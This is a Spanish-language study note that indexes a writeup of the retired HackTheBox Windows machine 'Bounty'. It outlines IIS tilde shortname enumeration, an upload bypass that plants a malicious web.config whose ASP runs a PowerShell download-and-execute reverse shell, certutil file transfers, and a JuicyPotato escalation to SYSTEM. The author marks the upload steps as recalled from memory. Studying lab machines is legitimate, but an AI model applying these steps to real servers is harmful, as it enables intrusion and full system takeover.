---
tipo: fuente
autor: "HackTheBox"
url: "https://app.hackthebox.com/machines/Bounty"
formato: máquina
leido: 
aliases:
  - HTB Bounty
  - Bounty
tags:
  - dominio/web
  - plataforma/windows
---

# @htb-bounty

## De qué va

Máquina **Bounty** de HackTheBox (Windows, dificultad Fácil, retirada). IIS clásico: **enumeración de nombres cortos (tilde)** revela un endpoint de subida, un **bypass de file upload** sube un `web.config` que IIS ejecuta como ASP (RCE), y el privesc es el abuso de **`SeImpersonatePrivilege`** con JuicyPotato.

Esto es la **nota índice del writeup** (literatura). El criterio de cada técnica vive en su nota; acá queda la cadena concreta. Datos de un box retirado = públicos, no caducan. Objetivo = `10.10.10.X`; atacante = `10.10.14.x`.

## Cadena en una línea

`nmap` (IIS 80) → **IIS shortname scanner** (`~` tilde) revela `upload*` + `transf*` → `/transfer.aspx` + `/uploadedfiles/` → **bypass de upload** (blacklist, pasa `.config`) → **web.config con ASP** (RCE) → apppool user con **SeImpersonatePrivilege** → **JuicyPotato** → SYSTEM.

## Reconocimiento

> **Técnica:** [[MOC - Reconocimiento web]] (IIS shortname/tilde, candidato)
>
> 1. `nmap` → solo **80** (IIS), página estática.
> 2. **IIS shortname (tilde 8.3)**: `iis_shortname_scanner` → existe un dir `upload*` y un archivo `transf*`.
> 3. Con esas pistas, `dirsearch` acotado → `/uploadedfiles/` y `/transfer.aspx`.

^recon

## Foothold — file upload bypass → web.config RCE

> [!warning] Pasos de memoria — verificar el `web.config` ASP (byte-sensible)
> **Técnica:** [[MOC - File upload]] · [[File upload - archivos maliciosos - matriz de referencia]] (candidato: web.config ASP RCE)
>
> 1. `transfer.aspx` sube archivos pero rechaza `.aspx` (blacklist). Fuzzing de extensión con Burp Intruder → **`.config` pasa** el filtro.
> 2. Subo un **`web.config` malicioso**: en `<handlers>` mapeo `*.config` a `asp.dll`, y abajo incrusto VBScript (`<% ... %>`) que corre `powershell IEX (downloadstring shell.ps1)`.
> 3. Navego a `/uploadedfiles/web.config` → IIS ejecuta el ASP → reverse shell como el usuario del apppool.
> 4. **Confirma:** shell; `user.txt`.

^upload

## Privesc — SeImpersonatePrivilege (JuicyPotato)

> **Técnica:** abuso de `SeImpersonatePrivilege` (candidato a zettel: familia Potato) · [[MOC - Post-explotación]]
>
> 1. `whoami /priv` → **`SeImpersonatePrivilege`** habilitado (típico de cuentas de servicio IIS).
> 2. Transfiero `JuicyPotato.exe` + un `reverse.exe` (`msfvenom`) con `certutil -urlcache -split -f`.
> 3. `jp.exe -t * -p C:\temp\reverse.exe -l 443` → suplanta el token de un servicio SYSTEM.
> 4. **Confirma:** reverse shell como `nt authority\system`; `root.txt`.

^potato

## Qué me llevo

- [ ] Técnicas que alimenta este box → [[MOC - File upload]] · [[File upload - archivos maliciosos - matriz de referencia]] (`probado:` → fecha real **solo si lo corrí**, `contexto: htb-bounty`)
- [ ] Candidato a zettel (reincidente en Windows): **abuso de `SeImpersonatePrivilege`** (familia Potato: Juicy/Rogue/Godzilla/Print) — el privesc Windows más común desde un servicio. Encaja en la futura *Enumeración de privesc Windows - matriz*.
- [ ] Candidato: **IIS shortname (tilde 8.3)** como técnica de recon, y **web.config ASP RCE** como fila de la matriz de archivos maliciosos.

## Notas

Writeup índice, no monolito (anti-patrón en [[Estructura del vault]]). Bounty concentra tres clásicos de IIS: **tilde enum**, **web.config como webshell**, y **SeImpersonate → Potato**. Los dos últimos son muy reutilizables en Windows moderno. Datos del box son de un retirado público: no es dato de cliente.
